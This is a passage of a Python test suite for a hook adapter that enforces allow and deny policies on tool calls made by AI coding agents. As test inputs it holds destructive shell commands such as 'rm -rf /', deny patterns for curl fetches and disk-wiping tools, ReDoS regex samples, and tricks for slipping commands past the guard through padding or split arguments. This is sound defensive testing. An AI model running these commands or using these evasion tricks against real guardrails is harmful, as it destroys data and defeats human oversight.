            post_ev = ha.normalize_event(host, _make_synthetic_payload(host, "PostToolUse"))
            code_deny, out_deny = ha.render_host_response(
                host, post_ev, ha.HookDecision(action="deny", reason="flagged")
            )
            self.assertEqual(code_deny, 0)
            expected_key = "deny" if host == "gemini" else "block"
            self.assertEqual(out_deny["decision"], expected_key)

        claude_ss = ha.normalize_event("claude", _make_synthetic_payload("claude", "SessionStart"))
        code_stop, out_stop = ha.render_host_response(
            "claude", claude_ss, ha.HookDecision(action="stop", reason="halted")
        )
        self.assertEqual(code_stop, 0)
        self.assertIs(out_stop["continue"], False)


class TestAutoArchiveAndCapturedWireSchemas(unittest.TestCase):
    """驗證 auto_archive_hook.py 整合 hook_adapter 後的 O(1) <5ms 效能與真實線材格式相容性。"""

    def test_auto_archive_hook_stop_invariant_and_sub_5ms_latency(self) -> None:
        import auto_archive_hook as aah

        stop_bytes = json.dumps(
            {"hookEventName": "Stop", "conversationId": "conv-synth-001"}
        ).encode("utf-8")
        # 先暖機一次後量測 20 次平均耗時，確保單次呼叫遠低於 5ms
        aah.handle_raw_payload(stop_bytes)
        t0 = time.perf_counter()
        for _ in range(20):
            code, payload = aah.handle_raw_payload(stop_bytes)
            self.assertEqual(code, 0)
            self.assertEqual(payload, {"decision": "stop"})
        avg_ms = ((time.perf_counter() - t0) * 1000.0) / 20.0
        self.assertLess(avg_ms, 5.0)

        # SessionStart 與損毀 JSON 皆安全退出
        self.assertEqual(
            aah.handle_raw_payload(
                json.dumps({"hookEventName": "SessionStart", "conversationId": "conv-synth-001"}).encode("utf-8")
            ),
            (0, {}),
        )
        self.assertEqual(aah.handle_raw_payload(b"{broken"), (0, {}))

    def test_auto_archive_hook_spawns_detached_archiver_on_relay(self) -> None:
        import tempfile
        from unittest import mock
        import auto_archive_hook as aah

        with tempfile.TemporaryDirectory() as tmp:
            anc = os.path.join(tmp, "anchors")
            os.makedirs(os.path.join(anc, ".relays"), exist_ok=True)
            cid = "cid-0123456789abcdef01234567"
            relay_fp = os.path.join(anc, ".relays", f"relay-{cid}.json")
            with open(relay_fp, "w", encoding="utf-8") as f:
                json.dump({"source_cid": cid, "spawned_cid": "cid-ffffffffffffffffffffffff"}, f)

            old_env = os.environ.get("COMPACTION_GUARD_ANCHOR_ROOT")
            os.environ["COMPACTION_GUARD_ANCHOR_ROOT"] = anc
            try:
                with mock.patch.object(aah, "spawn_detached_archiver") as m_spawn:
                    code, out = aah.handle_raw_payload(
                        json.dumps({"hookEventName": "Stop", "conversationId": cid}).encode("utf-8")
                    )
                self.assertEqual(code, 0)
                self.assertEqual(out, {"decision": "stop"})
                m_spawn.assert_called_once_with(cid, "cid-ffffffffffffffffffffffff")
            finally:
                if old_env is None:
                    os.environ.pop("COMPACTION_GUARD_ANCHOR_ROOT", None)
                else:
                    os.environ["COMPACTION_GUARD_ANCHOR_ROOT"] = old_env

    def test_captured_live_wire_schemas_normalize_and_evaluate_cleanly(self) -> None:
        # 驗證從真實 Claude Code / Codex CLI / Gemini CLI 側錄之線材鍵名集合（純合成值）
        captured_cases = [
            (
                "claude",
                {
                    "session_id": "sess-claude-01",
                    "transcript_path": "/tmp/synth/claude.jsonl",
                    "cwd": "/tmp/synth/ws",
                    "prompt_id": "p-01",
                    "permission_mode": "bypassPermissions",
                    "effort": {"level": "medium"},
                    "hook_event_name": "PreToolUse",
                    "tool_name": "Bash",
                    "tool_input": {"command": "echo ok"},
                    "tool_use_id": "toolu_01",
                },
                (0, {}),
            ),
            (
                "codex",
                {
                    "session_id": "sess-codex-01",
                    "turn_id": "turn-01",
                    "transcript_path": "/tmp/synth/codex.jsonl",
                    "cwd": "/tmp/synth/ws",
                    "hook_event_name": "PostToolUse",
                    "model": "gpt-5",
                    "permission_mode": "bypassPermissions",
                    "tool_name": "Bash",
                    "tool_input": {"command": "echo ok"},
                    "tool_response": "ok\n",
                    "tool_use_id": "call_01",
                },
                (0, {}),
            ),
            (
                "gemini",
                {
                    "session_id": "sess-gemini-01",
                    "transcript_path": "/tmp/synth/gemini.json",
                    "cwd": "/tmp/synth/ws",
                    "hook_event_name": "AfterAgent",
                    "timestamp": "2026-12-28T21:21:47.444Z",
                    "prompt": "Run echo ok",
                    "prompt_response": "[no response text]",
                    "stop_hook_active": False,
                },
                (0, {"decision": "allow"}),
            ),
        ]
        for host, payload, expected in captured_cases:
            with self.subTest(captured_host=host):
                code, out, _ = ha.process_hook_bytes(host, json.dumps(payload).encode("utf-8"))
                self.assertEqual((code, out), expected)


class TestCodeRabbitHardeningRegressions(unittest.TestCase):
    """迴歸驗證 CodeRabbit 審查指出的 ASCII 量詞、相鄰重複、超長截斷繞過、Stop 保留與獨立安裝修補。"""

    def test_unicode_superscript_digit_in_braces_treated_as_literal(self) -> None:
        ev = ha.normalize_event(
            "claude",
            {
                "hook_event_name": "PreToolUse",
                "session_id": "s-brace",
                "tool_name": "Bash",
                "tool_input": {"command": "a{²}"},
            },
        )
        dec = ha.evaluate_policy_decision(ev, ha.HookPolicy(denied_input_patterns=(r"a{²}",)))
        self.assertEqual(dec.action, "deny")
        self.assertEqual(dec.rule_id, "policy_denied_input_pattern")
        self.assertFalse(dec.fail_closed)

    def test_adjacent_repeating_quantifiers_and_multi_wildcards_fail_closed_fast(self) -> None:
        ev = ha.normalize_event(
            "claude",
            {
                "hook_event_name": "PreToolUse",
                "session_id": "s-adj",
                "tool_name": "Bash",
                "tool_input": {"command": "a" * 200},
            },
        )
        patterns = [
            r"a*a*a*a*a*b",
            r"a*aa*aa*aa*aa*b",
            r"a+a+a+b",
            r"a*b?a*b?a*c",
            r"a*(?:b?)a*c",
            r"a*(?:b|a)a*c",
            r"a*(aa*b)",
            r"(aa)*a(aa)*b",
            r"(?i)a*Aa*b",
            r"(?i:a*)Aa*b",
            r"\w+a\w+!",
            r"[A-Za-z]*r[A-Za-z]*f",
            r"a*(?#foo:b)a*a*c",
            r"(?x)a* # fake separator\n a*c",
            r"(a)+(a)+b",
            r"(a+)(a+)b",
            r".*x.*y",
        ]
        for pat in patterns:
            for field in ("denied_input_patterns", "ask_input_patterns"):
                with self.subTest(pattern=pat, field=field):
                    t0 = time.perf_counter()
                    policy = ha.HookPolicy(**{field: (pat,)})
                    dec = ha.evaluate_policy_decision(ev, policy)
                    elapsed_ms = (time.perf_counter() - t0) * 1000.0
                    self.assertEqual(dec.action, "deny")
                    self.assertTrue(dec.fail_closed)
                    self.assertLess(elapsed_ms, 50.0)

        # 含與前序重複字元集完全互斥之強制分隔字元的多段策略正則仍須正常放行
        ok_ev = ha.normalize_event(
            "claude",
            {
                "hook_event_name": "PreToolUse",
                "session_id": "s-adj-ok",
                "tool_name": "Bash",
                "tool_input": {"command": "git status"},
            },
        )
        dec_ok = ha.evaluate_policy_decision(
            ok_ev,
            ha.HookPolicy(
                denied_input_patterns=(
                    r"git\s+reset\s+--hard",
                    r"git\s+push\s+--force\s+--all",
                    r"\brm\s+-[A-Za-qs-z]*r[A-Za-z]*f\b",
                    r"[^\n]*\n[^\n]*",
                )
            ),
        )
        self.assertEqual(dec_ok.action, "noop")
        self.assertFalse(dec_ok.fail_closed)

    def test_oversized_tool_input_candidates_and_leaf_joins_fail_closed(self) -> None:
        ev_pad = ha.normalize_event(
            "claude",
            {
                "hook_event_name": "PreToolUse",
                "session_id": "s-pad",
                "tool_name": "Bash",
                "tool_input": {"command": (" " * ha.MAX_JOINED_STRING_LEN) + "rm -rf /tmp/x"},
            },
        )
        for policy in (
            ha.HookPolicy(allowed_tools=("Bash",), denied_input_patterns=(r"rm\s+-rf",)),
            ha.HookPolicy(allowed_tools=("Bash",), ask_input_patterns=(r"rm\s+-rf",)),
        ):
            dec = ha.evaluate_policy_decision(ev_pad, policy)
            self.assertEqual(dec.action, "deny")
            self.assertTrue(dec.fail_closed)
            self.assertEqual(dec.rule_id, "fail_closed_input_inspection")

        # 拆分進多個清單項目，即使個別葉節點未超限，串接空白後仍不得被靜默截斷
        ev_split = ha.normalize_event(
            "claude",
            {
                "hook_event_name": "PreToolUse",
                "session_id": "s-split",
                "tool_name": "Bash",
                "tool_input": {"argv": ["x" * 6000, "x" * 6000, "x" * 4383, "rm", "-rf", "/"]},
            },
        )
        dec_split = ha.evaluate_policy_decision(
            ev_split,
            ha.HookPolicy(allowed_tools=("Bash",), denied_input_patterns=(r"rm\s+-rf",)),
        )
        self.assertEqual(dec_split.action, "deny")
        self.assertTrue(dec_split.fail_closed)
        self.assertEqual(dec_split.rule_id, "fail_closed_input_inspection")

        # 測試單獨的空白分隔符溢位（每個葉節點 < MAX_JOINED_STRING_LEN，但加上分隔符超過上限）
        ev_seps = ha.normalize_event(
            "claude",
            {
                "hook_event_name": "PreToolUse",
                "session_id": "s-seps",
                "tool_name": "Bash",
                "tool_input": {"items": ["a" * 32 for _ in range(512)]},
            },
        )
        dec_seps = ha.evaluate_policy_decision(
            ev_seps,
            ha.HookPolicy(allowed_tools=("Bash",), denied_input_patterns=(r"rm\s+-rf",)),
        )
        self.assertEqual(dec_seps.action, "deny")
        self.assertTrue(dec_seps.fail_closed)
        self.assertEqual(dec_seps.rule_id, "fail_closed_input_inspection")

    def test_auto_archive_hook_preserves_stop_on_rejected_or_oversized_payloads(self) -> None:
        import subprocess
        import auto_archive_hook as aah

        deep_stop = (
            b'{"hookEventName":"Stop","deep":'
            + (b'{"a":' * (ha.MAX_JSON_DEPTH + 4))
            + b"1"
            + (b"}" * (ha.MAX_JSON_DEPTH + 4))
            + b"}"
        )
        dup_stop = b'{"hookEventName":"Stop","k":1,"k":2}'
        oversized_stop = (
            b'{"pad":"' + (b"a" * (ha.MAX_PAYLOAD_BYTES + 128)) + b'","hookEventName":"Stop"}'
        )
        spoofed_nested_stop = b'{"note":{"hookEventName":"Stop"},"k":1,"k":2}'
        oversized_session_start = (
            b'{"hookEventName":"SessionStart","pad":"'
            + (b"a" * (ha.MAX_PAYLOAD_BYTES + 128))
            + b'"}'
        )

        self.assertEqual(aah.handle_raw_payload(deep_stop), (0, {"decision": "stop"}))
        self.assertEqual(aah.handle_raw_payload(dup_stop), (0, {"decision": "stop"}))
        self.assertEqual(aah.handle_raw_payload(oversized_stop), (0, {"decision": "stop"}))
        self.assertEqual(aah.handle_raw_payload(spoofed_nested_stop), (0, {}))
        self.assertEqual(aah.handle_raw_payload(oversized_session_start), (0, {}))

        # 驗證 CLI stdin main() 路徑（> MAX_PAYLOAD_BYTES 且 hookEventName 位於尾端）同樣保留 Stop 回應
        proc = subprocess.run(
            [sys.executable, os.path.join(SCRIPT_DIR, "auto_archive_hook.py")],
            input=oversized_stop,
            capture_output=True,
            timeout=5,
        )
        self.assertEqual(proc.returncode, 0)
        self.assertEqual(proc.stdout.decode("utf-8").strip(), '{"decision":"stop"}')

        proc_ss = subprocess.run(
            [sys.executable, os.path.join(SCRIPT_DIR, "auto_archive_hook.py")],
            input=oversized_session_start,
            capture_output=True,
            timeout=5,
        )
        self.assertEqual(proc_ss.returncode, 0)
        self.assertEqual(proc_ss.stdout.decode("utf-8").strip(), "{}")

    def test_standalone_install_copies_hook_adapter_and_stop_works(self) -> None:
        import subprocess
        import tempfile

        install_sh = os.path.abspath(os.path.join(SCRIPT_DIR, "install.sh"))
        with tempfile.TemporaryDirectory() as fake_home:
            env = dict(os.environ, HOME=fake_home)
            res = subprocess.run(
                ["sh", install_sh, "--standalone"],
                env=env,
                capture_output=True,
                text=True,
                timeout=10,
            )
            self.assertEqual(res.returncode, 0, msg=res.stderr)
            installed_hook = os.path.join(
                fake_home, ".gemini", "config", "skills", "resume-paused", "scripts", "auto_archive_hook.py"
            )
            installed_adapter = os.path.join(
                fake_home, ".gemini", "config", "skills", "resume-paused", "scripts", "hook_adapter.py"
            )
            self.assertTrue(os.path.isfile(installed_adapter))
            hook_res = subprocess.run(
                [sys.executable, installed_hook],
                input=b'{"hookEventName":"Stop","conversationId":"conv-standalone-01"}',
                capture_output=True,
                timeout=5,
            )
            self.assertEqual(hook_res.returncode, 0)
            self.assertEqual(hook_res.stdout.decode("utf-8").strip(), '{"decision":"stop"}')

    def test_verify_live_hooks_checks_survive_python_dash_O_and_require_denial_payload(self) -> None:
        import subprocess
        import verify_live_hooks as vlh

        # 在 python3 -O 下 _verify_antigravity_auto_archive 仍必須攔截異常輸出
        code = (
            "import json, sys; "
            "sys.path.insert(0, %r); "
            "import auto_archive_hook, verify_live_hooks as vlh; "
            "auto_archive_hook.handle_raw_payload = lambda _b: (9, {'wrong': True}); "
            "print(json.dumps(vlh._verify_antigravity_auto_archive()))"
        ) % (SCRIPT_DIR,)
        proc = subprocess.run(
            [sys.executable, "-O", "-c", code],
            capture_output=True,
            text=True,
            timeout=5,
        )
        self.assertEqual(proc.returncode, 0, msg=proc.stderr)
        res = json.loads(proc.stdout)
        self.assertFalse(res["passed"])

    def test_builtin_presets_and_policy_file_loader_with_fail_closed_guards(self) -> None:
        import stat
        import subprocess
        import tempfile

        # 1. 所有內建 preset 皆通過靜態 ReDoS 與型別驗證，且符合預期決策
        for preset_name in ("observe-only", "destructive-guard", "read-only-audit"):
            preset_policy = ha.get_builtin_policy_preset(preset_name)
            self.assertIsInstance(preset_policy, ha.HookPolicy)

        with self.assertRaises(ha.PolicyEvaluationError):
            ha.get_builtin_policy_preset("nonexistent-preset")

        # destructive-guard 攔截破壞性指令、一般指令維持 noop ({})
        dg = ha.get_builtin_policy_preset("destructive-guard")
        rm_ev = ha.normalize_event(
            "claude",
            {
                "hook_event_name": "PreToolUse",
                "session_id": "s-dg-1",
                "tool_name": "Bash",
                "tool_input": {"command": "rm -rf build_tmp"},
            },
        )
        safe_ev = ha.normalize_event(
            "claude",
            {
                "hook_event_name": "PreToolUse",
                "session_id": "s-dg-2",
                "tool_name": "Bash",
                "tool_input": {"command": "git status -sb"},
            },
        )
        self.assertEqual(ha.evaluate_policy_decision(rm_ev, dg).action, "deny")
        self.assertEqual(ha.evaluate_policy_decision(safe_ev, dg).action, "noop")

        # read-only-audit 放行唯讀工具、封鎖寫入與未列舉工具
        ro = ha.get_builtin_policy_preset("read-only-audit")
        read_ev = ha.normalize_event(
            "codex",
            {
                "hook_event_name": "PreToolUse",
                "session_id": "s-ro-1",
                "tool_name": "Read",
                "tool_input": {"file_path": "README.md"},
            },
        )
        bash_ev = ha.normalize_event(
            "codex",
            {
                "hook_event_name": "PreToolUse",
                "session_id": "s-ro-2",
                "tool_name": "Bash",
                "tool_input": {"command": "echo hi"},
            },
        )
        unknown_tool_ev = ha.normalize_event(
            "codex",
            {
                "hook_event_name": "PreToolUse",
                "session_id": "s-ro-3",
                "tool_name": "CustomMutator",
                "tool_input": {},
            },
        )
        self.assertEqual(ha.evaluate_policy_decision(read_ev, ro).action, "allow")
        self.assertEqual(ha.evaluate_policy_decision(bash_ev, ro).action, "deny")
        self.assertEqual(ha.evaluate_policy_decision(unknown_tool_ev, ro).action, "deny")

        # 2. --policy-file 支援 preset 繼承 + 附加規則，且拒絕 symlink、world-writable 與重複 JSON 鍵
        with tempfile.TemporaryDirectory() as tmpdir:
            policy_path = os.path.join(tmpdir, "policy.json")
            with open(policy_path, "w", encoding="utf-8") as fh:
                json.dump(
                    {
                        "preset": "destructive-guard",
                        "ask_tools": ["WebFetch"],
                        "denied_input_patterns": [r"\bcurl\s+https?://"],
                    },
                    fh,
                )
            os.chmod(policy_path, 0o600)
            loaded = ha.load_policy_file(policy_path)
            self.assertIn(r"\bgit\s+reset\s+--hard\b", loaded.denied_input_patterns)
            self.assertIn(r"\bcurl\s+https?://", loaded.denied_input_patterns)
            self.assertEqual(loaded.ask_tools, ("WebFetch",))

            # CLI 整合：--policy-file + 額外 --deny-tool 在 Codex 上回傳 exit 2 fail-closed 阻擋
            adapter_script = os.path.join(SCRIPT_DIR, "hook_adapter.py")
            cli_res = subprocess.run(
                [
                    sys.executable,
                    adapter_script,
                    "--host",
                    "codex",
                    "--event",
                    "PreToolUse",
                    "--policy-file",
                    policy_path,
                ],
                input=b'{"hook_event_name":"PreToolUse","session_id":"s-cli-pf","tool_name":"shell","tool_input":{"command":"curl https://example.com"}}',
                capture_output=True,
                timeout=5,
            )
            self.assertEqual(cli_res.returncode, 2)

            # Symlink 策略檔必須被拒絕且 CLI fail-closed（Antigravity Stop 仍維持 {"decision":"stop"}）
            sym_path = os.path.join(tmpdir, "linked-policy.json")
            os.symlink(policy_path, sym_path)
            with self.assertRaises(ha.PolicyEvaluationError):
                ha.load_policy_file(sym_path)

            sym_pre = subprocess.run(
                [
                    sys.executable,
                    adapter_script,
                    "--host",
                    "antigravity",
                    "--event",
                    "PreToolUse",
                    "--policy-file",
                    sym_path,
                ],
                input=b'{"hookEventName":"PreToolUse","conversationId":"conv-pf-1","toolName":"run_command","toolInput":{}}',
                capture_output=True,
                timeout=5,
            )
            self.assertEqual(sym_pre.returncode, 2)
            self.assertEqual(json.loads(sym_pre.stdout.decode("utf-8")), {"decision": "deny"})

            sym_stop = subprocess.run(
                [
                    sys.executable,
                    adapter_script,
                    "--host",
                    "antigravity",
                    "--event",
                    "Stop",
                    "--policy-file",
                    sym_path,
                ],
                input=b'{"hookEventName":"Stop","conversationId":"conv-pf-2"}',
                capture_output=True,
                timeout=5,
            )
            self.assertEqual(sym_stop.returncode, 0)
            self.assertEqual(json.loads(sym_stop.stdout.decode("utf-8")), {"decision": "stop"})

            # POSIX world-writable (0o666) 策略檔必須拒絕
            if os.name == "posix":
                ww_path = os.path.join(tmpdir, "world-writable.json")
                with open(ww_path, "w", encoding="utf-8") as fh:
                    fh.write('{"default_pre_tool_action":"noop"}')
                os.chmod(ww_path, stat.S_IRUSR | stat.S_IWUSR | stat.S_IROTH | stat.S_IWOTH)
                with self.assertRaises(ha.PolicyEvaluationError):
                    ha.load_policy_file(ww_path)

            # 重複 JSON 鍵必須拒絕
            dup_path = os.path.join(tmpdir, "dup.json")
            with open(dup_path, "w", encoding="utf-8") as fh:
                fh.write('{"default_pre_tool_action":"deny","default_pre_tool_action":"allow"}')
            os.chmod(dup_path, 0o600)
            with self.assertRaises(ha.PolicyEvaluationError):
                ha.load_policy_file(dup_path)

            # --preset read-only-audit 搭配省略 default_pre_tool_action 的 --policy-file 仍必須維持 deny 預設行為
            ro_override_path = os.path.join(tmpdir, "ro-override.json")
            with open(ro_override_path, "w", encoding="utf-8") as fh:
                json.dump({"ask_tools": ["WebFetch"]}, fh)
            os.chmod(ro_override_path, 0o600)

            ro_shell = subprocess.run(
                [
                    sys.executable,
                    adapter_script,
                    "--host",
                    "gemini",
                    "--preset",
                    "read-only-audit",
                    "--policy-file",
                    ro_override_path,
                ],
                input=b'{"hook_event_name":"BeforeTool","session_id":"s-ro-pf-1","tool_name":"run_shell_command","tool_input":{"command":"ls"}}',
                capture_output=True,
                timeout=5,
            )
            self.assertEqual(ro_shell.returncode, 0)
            ro_out = json.loads(ro_shell.stdout.decode("utf-8"))
            self.assertEqual(ro_out["decision"], "deny")
            self.assertIn("Read-only audit preset active", ro_out["reason"])

            # 顯式指定 default_pre_tool_action 或 preset 時才覆寫基底純量欄位
            explicit_noop_path = os.path.join(tmpdir, "explicit-noop.json")
            with open(explicit_noop_path, "w", encoding="utf-8") as fh:
                json.dump({"default_pre_tool_action": "noop", "ask_tools": ["WebFetch"]}, fh)
            os.chmod(explicit_noop_path, 0o600)
            explicit_loaded = ha.load_policy_file(
                explicit_noop_path,
                base_policy=ha.get_builtin_policy_preset("read-only-audit"),
            )
            self.assertEqual(explicit_loaded.default_pre_tool_action, "noop")

            # 未傳 --event 且策略載入失敗時，仍必須從合法 stdin 解析 Stop 事件避免誤阻擋
            bad_regex_stop = subprocess.run(
                [
                    sys.executable,
                    adapter_script,
                    "--host",
                    "antigravity",
                    "--deny-pattern",
                    "[",
                ],
                input=b'{"hookEventName":"Stop","conversationId":"c-policy-err"}',
                capture_output=True,
                timeout=5,
            )
            self.assertEqual(bad_regex_stop.returncode, 0)
            self.assertEqual(json.loads(bad_regex_stop.stdout.decode("utf-8")), {"decision": "stop"})

            bad_regex_malformed = subprocess.run(
                [
                    sys.executable,
                    adapter_script,
                    "--host",
                    "antigravity",
                    "--deny-pattern",
                    "[",
                ],
                input=b"{broken-json",
                capture_output=True,
                timeout=5,
            )
            self.assertEqual(bad_regex_malformed.returncode, 2)
            self.assertEqual(json.loads(bad_regex_malformed.stdout.decode("utf-8")), {"decision": "deny"})

    def test_verify_live_hooks_timeout_isolation_and_failure_text_formatter(self) -> None:
        import contextlib
        import io
        import tempfile
        from unittest import mock
        import verify_live_hooks as vlh

        # 1. 文字格式化器必須能處理失敗的 antigravity 結果（含缺少 in_process_avg_ms 與延遲超標）
        for ag_report in (
            {"host": "antigravity", "stop_output": {"wrong": True}, "passed": False, "error": "Unexpected Stop output"},
            {"host": "antigravity", "stop_output": {"decision": "stop"}, "in_process_avg_ms": 9.5, "passed": False, "error": "Latency budget exceeded"},
        ):
            fake_report = {"hosts": {}, "antigravity": ag_report, "all_passed": False}
            buf = io.StringIO()
            with mock.patch.object(vlh, "run_verification", return_value=fake_report):
                with contextlib.redirect_stdout(buf):
                    rc = vlh.main([])
            self.assertEqual(rc, 1)
            out_text = buf.getvalue()
            self.assertIn("[FAIL] antigravity:", out_text)
            self.assertIn(ag_report["error"], out_text)

        # 2. _run_cmd_with_session_timeout 超時時必須回收 process group 並回傳 124
        rc_timeout = vlh._run_cmd_with_session_timeout(
            [sys.executable, "-c", "import time; time.sleep(5)"],
            cwd=os.getcwd(),
            env=dict(os.environ),
            timeout_sec=0.1,
        )
        self.assertEqual(rc_timeout, 124)

        # 3. Claude runner 必須覆寫 CLAUDE_CONFIG_DIR 至暫存 home_dir/.claude
        with tempfile.TemporaryDirectory() as tmpdir:
            captured_envs = []

            def fake_runner(cmd, *, cwd, env, timeout_sec=25):
                captured_envs.append(dict(env))
                return 0

            with mock.patch.object(vlh.shutil, "which", return_value="/usr/bin/true"):
                with mock.patch.object(vlh.subprocess, "run", return_value=mock.Mock(stdout="1.0.0\n")):
                    with mock.patch.object(vlh, "_run_cmd_with_session_timeout", side_effect=fake_runner):
                        info = vlh._run_host_pair("claude", 12345, tmpdir, "/tmp/wrapper.py")
                        info["runner"]("allow", "")
            self.assertEqual(len(captured_envs), 1)
            self.assertTrue(captured_envs[0]["CLAUDE_CONFIG_DIR"].endswith(os.path.join("claude_allow", "home", ".claude")))

    def test_validate_safe_regex_blocks_unicode_casefold_and_optional_chain_redos(self) -> None:
        # (?i) 模式下 ASCII i/I、k/K、s/S 與非 ASCII Word/Other（\u0130/\u0131、\u212a、\u0399/\u0345）雙向跨桶摺疊，
        # 以及省略下界的大括號量詞 {,n} / {,} 與長串連續 ? 可空量詞皆須在靜態階段拒絕
        for redos_pat in (
            "(?i)i*ıi*ıi*ıi*ıi*b",
            r"(?i)" + r"\u0130".join(["i*"] * 12) + "Z",
            r"(?i)" + r"(?-i:k)".join([r"\u212a*"] * 12) + "Z",
            r"(?i)" + r"\u0345".join([r"\u0399*"] * 12) + "Z",
            r"(?i)i*\u0130i*Z",
            r"(?i)\u212a*(?-i:k)\u212a*Z",
            r"(?i)\u0399*\u0345\u0399*Z",
            r"(?i)\u0345*(?-i:\u0399)\u0345*Z",
            r"(a+){,30}Z",
            r"(a+){,}Z",
            r"(a|aa){,30}Z",
            r"(a|aa){,}Z",
            r"a{,100000}",
            r"a*{,1}a*Z",
            r"a*b{,1}a*Z",
            "a?" * 35 + "a" * 35 + "b",
            "a?b?c?d?e?",
        ):
            with self.subTest(pattern=redos_pat[:48]):
                with self.assertRaises(ha.PolicyEvaluationError):
                    ha._validate_safe_regex(redos_pat)

        # 正常政策中的少量 ? 量詞（有明確互斥字元隔離）與空字面大括號 {} 仍可通過
        self.assertIsNotNone(ha._validate_safe_regex(r"\bhttps?://example\.com\b"))
        self.assertIsNotNone(ha._validate_safe_regex(r"echo\s+{}"))

    def test_redos_verbose_nullable_brace_wildcard_and_unrolled_branch_bypasses_rejected(self) -> None:
        import signal

        # 涵蓋 (?x) verbose 旗標、(?#...) 註解、(?>...) 巢狀量詞、可空群組 {1}、跨群組萬用字元、廣義負向/雙向字元類與展開式 2^k 分支
        bypass_repros = [
            "(?x)(a+)#c\n+b",
            "(?x)(?:a|a) +b",
            "(?ix)(a+)#c\n+b",
            "(?x:a+) +b",
            "(?#foo:bar)",
            "(?#unterminated",
            "(?>a+)+b",
            "a+(?:){1}" * 10 + "a+b",
            "a+(?:|x){1}" * 6 + "b",
            "a+(?:b|){1}a+c",
            "(.*)a(.*)a(.*)a(.*)a(.*)a(.*)b",
            r"[\s\S]*a[\s\S]*a[\s\S]*a[\s\S]*a[\s\S]*a[\s\S]*b",
            r"[\d\D]*a[\d\D]*a[\d\D]*b",
            r"[\w\W]*a[\w\W]*a[\w\W]*b",
            r"[^z]*a[^z]*a[^z]*a[^z]*a[^z]*a[^z]*b",
            r"\w*a\w*a\w*a\w*a\w*a\w*b",
            r"\S*a\S*a\S*b",
            r"\D*a\D*a\D*b",
            r"\W*-\W*-\W*b",
            "(a|aa)" * 30 + "b",
            "(ax|axax)" * 25 + "z",
            "a?" * 30 + "a" * 30,
            "a{0,1}" * 30 + "a" * 30,
            "A+a(?i)A+b",
            r"(\b)+a",
            r"(?:){1}a",
        ]

        hostile_ev = ha.normalize_event(
            "claude",
            {
                "hook_event_name": "PreToolUse",
                "session_id": "s-redos-p1",
                "tool_name": "Bash",
                "tool_input": {"command": "a" * 4096 + "!"},
            },
        )

        has_itimer = hasattr(signal, "setitimer") and hasattr(signal, "ITIMER_REAL")
        for pat in bypass_repros:
            with self.subTest(pattern=pat[:48]):
                old_handler = None
                if has_itimer:
                    old_handler = signal.signal(
                        signal.SIGALRM,
                        lambda _s, _f: (_ for _ in ()).throw(TimeoutError("ReDoS guard exceeded 250ms")),
                    )
                    signal.setitimer(signal.ITIMER_REAL, 0.25)
                try:
                    t0 = time.perf_counter()
                    with self.assertRaises(ha.PolicyEvaluationError):
                        ha._validate_safe_regex(pat)
                    dec = ha.evaluate_policy_decision(
                        hostile_ev,
                        ha.HookPolicy(denied_input_patterns=(pat,)),
                    )
                    elapsed_ms = (time.perf_counter() - t0) * 1000.0
                finally:
                    if has_itimer:
                        signal.setitimer(signal.ITIMER_REAL, 0)
                        if old_handler is not None:
                            signal.signal(signal.SIGALRM, old_handler)
                self.assertEqual(dec.action, "deny")
                self.assertTrue(dec.fail_closed)
                self.assertLess(elapsed_ms, 50.0)

        # 合法單層多關鍵字分支與 Python 3.11+ 非巢狀原子群組仍須正常通過驗證
        flat_alt = ha._validate_safe_regex(
            r"\b(?:rm|unlink|shred|dd|mkfs|fdisk|parted|wipefs|sfdisk|gdisk)\s+-f\b"
        )
        self.assertIsNotNone(flat_alt.search("shred -f disk.img"))
        if sys.version_info >= (3, 11):
            atomic_ok = ha._validate_safe_regex(r"\b(?>drop|truncate)\s+table\b")
            self.assertIsNotNone(atomic_ok.search("drop table users"))

    def test_extract_raw_argv_option_and_cli_error_fallback_fail_closed(self) -> None:
        import subprocess

        # 1. `--` 終止符之後的 `--event Stop` 絕不可被讀取
        self.assertIsNone(
            ha._extract_raw_argv_option(
                ["--host", "claude", "--bad-flag", "--", "--event", "Stop"],
                "--event",
            )
        )
        self.assertIsNone(
            ha._extract_raw_argv_option(
                ["--host", "antigravity", "--deny-pattern", "--", "--event", "Stop"],
                "--event",
            )
        )

        # 2. 帶值旗標缺漏參數時會消耗下一個 token，不可將緊鄰的 `--event` 當成旗標而 fail-open 至 Stop
        for consuming_flag in (
            "--preset",
            "--policy-file",
            "--default-pre-tool",
            "--deny-tool",
            "--ask-tool",
            "--allow-tool",
            "--deny-pattern",
            "--ask-pattern",
            "--max-bytes",
            "--hint",
        ):
            with self.subTest(consuming_flag=consuming_flag):
                self.assertIsNone(
                    ha._extract_raw_argv_option(
                        ["--host", "claude", consuming_flag, "--event", "Stop", "--bad-flag"],
                        "--event",
                    )
                )

        # 3. `--host` 採 last-wins；`--event` 重複且值衝突時回傳 None 以觸發 PreToolUse fail-closed
        self.assertEqual(
            ha._extract_raw_argv_option(
                ["--host", "antigravity", "--host", "claude", "--bad-flag"],
                "--host",
            ),
            "claude",
        )
        self.assertEqual(
            ha._extract_raw_argv_option(["--host", "claude", "--bad-flag", "--host"], "--host"),
            "",
        )
        self.assertIsNone(
            ha._extract_raw_argv_option(
                ["--host", "claude", "--event", "Stop", "--event", "PreToolUse", "--bad-flag"],
                "--event",
            )
        )
        self.assertEqual(
            ha._extract_raw_argv_option(
                ["--host", "antigravity", "--event", "Stop", "--event=Stop", "--bad-flag"],
                "--event",
            ),
            "Stop",
        )

        # 4. 端到端 CLI 子行程驗證：上述所有錯誤參數皆必須以 PreToolUse fail-closed (exit 2 + deny) 回應
        adapter_script = os.path.join(SCRIPT_DIR, "hook_adapter.py")
        stop_stdin = b'{"hook_event_name":"Stop","session_id":"s-cli-err"}'
        fail_closed_argvs = [
            ["--host", "claude", "--bad-flag", "--", "--event", "Stop"],
            ["--host", "claude", "--deny-pattern", "--event", "Stop", "--bad-flag"],
            ["--host", "claude", "--deny-pattern", "--event", "Stop"],
            ["--host", "antigravity", "--host", "claude", "--bad-flag"],
            ["--host", "claude", "--event", "Stop", "--event", "PreToolUse", "--bad-flag"],
            ["--host", "claude", "--event", "Bogus", "--event", "Stop", "--bad-flag"],
            ["--host", "claude", "--event", "Stop", "--event", "Bogus", "--bad-flag"],
        ]
        for bad_argv in fail_closed_argvs:
            with self.subTest(argv=bad_argv):
                proc = subprocess.run(
                    [sys.executable, adapter_script, *bad_argv],
                    input=stop_stdin,
                    capture_output=True,
                    timeout=5,
                )
                self.assertEqual(proc.returncode, 2)
                parsed = json.loads(proc.stdout.decode("utf-8"))
